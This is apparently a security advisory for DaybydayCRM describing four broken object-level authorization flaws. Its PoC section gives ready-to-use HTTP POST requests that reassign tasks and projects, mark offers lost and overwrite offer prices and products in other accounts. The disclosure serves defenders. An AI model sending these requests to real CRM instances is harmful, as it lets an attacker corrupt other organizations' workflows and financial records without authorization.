Summary
We discovered multiple Insecure Direct Object Reference (IDOR) / Broken Object Level Authorization (BOLA) vulnerabilities in DaybydayCRM. These vulnerabilities allow an authenticated attacker to manipulate data belonging to other users or organizations without proper authorization. Specifically, an attacker can modify task associations, reassign projects, change offer statuses, and modify offer details simply by knowing or enumerating the relevant external_id.

Details
The application fails to properly validate if the currently authenticated user has the necessary permissions to access or modify resources associated with specific UUIDs/IDs. The following API endpoints are affected:

Task Project Modification: /tasks/updateproject/{task_id} lacks authorization checks on the target project_external_id.

Project Assignee Modification: /projects/updateassign/{project_id} lacks authorization checks on the user_assigned_id.

Offer Status Modification: /offer/lost (and potentially /offer/won) lacks authorization checks on the offer_external_id.

Offer Details Modification: /offer/{offer_id}/update lacks authorization checks on the payload to modify offer data.

PoC
To reproduce these vulnerabilities, log in with an unprivileged or separate account (e.g., Account A), and send the following HTTP requests to modify resources belonging to another account (e.g., Account B).

Vulnerability 1: Unauthorized Modification of Task's Project
POST /tasks/updateproject/3a4fb3bb-d3db-49c6-8d05-161497b6156f HTTP/1.1
Host: [Target_IP]
Content-Type: application/x-www-form-urlencoded
Cookie: [Your_Valid_Cookies]

_token=[Your_Token]&project_external_id=[Target_Project_UUID]

Vulnerability 2: Unauthorized Modification of Project Assignee
POST /projects/updateassign/7a89e9c7-9bb8-467d-82d9-7bbb1f3612c1 HTTP/1.1
Host: [Target_IP]
Content-Type: application/x-www-form-urlencoded
Cookie: [Your_Valid_Cookies]

_token=[Your_Token]&user_assigned_id=[Target_User_ID]

Vulnerability 3: Unauthorized Modification of Offer Status (to Lost/Won)
POST /offer/lost HTTP/1.1
Host: [Target_IP]
Content-Type: application/x-www-form-urlencoded
Cookie: [Your_Valid_Cookies]

_token=[Your_Token]&offer_external_id=[Target_Offer_UUID]

Vulnerability 4: Unauthorized Modification of Offer Information
POST /offer/8255ad9a-2d47-4da6-9839-0e0578de0335/update HTTP/1.1
Host: [Target_IP]
Content-Type: application/json;charset=UTF-8
Cookie: [Your_Valid_Cookies]

[{"show":true,"title":"malicious_update","product":"f0b482c6-f05d-468f-8e91-c30397d79911","product_name":{"external_id":"f0b482c6-f05d-468f-8e91-c30397d79911","name":"malicious_update","divided_price":0},"errors":[],"price":1,"type":"pieces","comment":"malicious_update","quantity":"2"}]

Impact
These vulnerabilities severely impact the Integrity and Confidentiality of the CRM system.
An attacker with minimal privileges can:
Disrupt workflows by moving tasks to incorrect projects or reassigning projects to the wrong personnel.
Sabotage business deals by arbitrarily marking legitimate offers as "Lost".
Tamper with critical financial data by modifying the products, quantities, and prices within active offers.
This could lead to significant operational disruption and data corruption for organizations using the CRM.
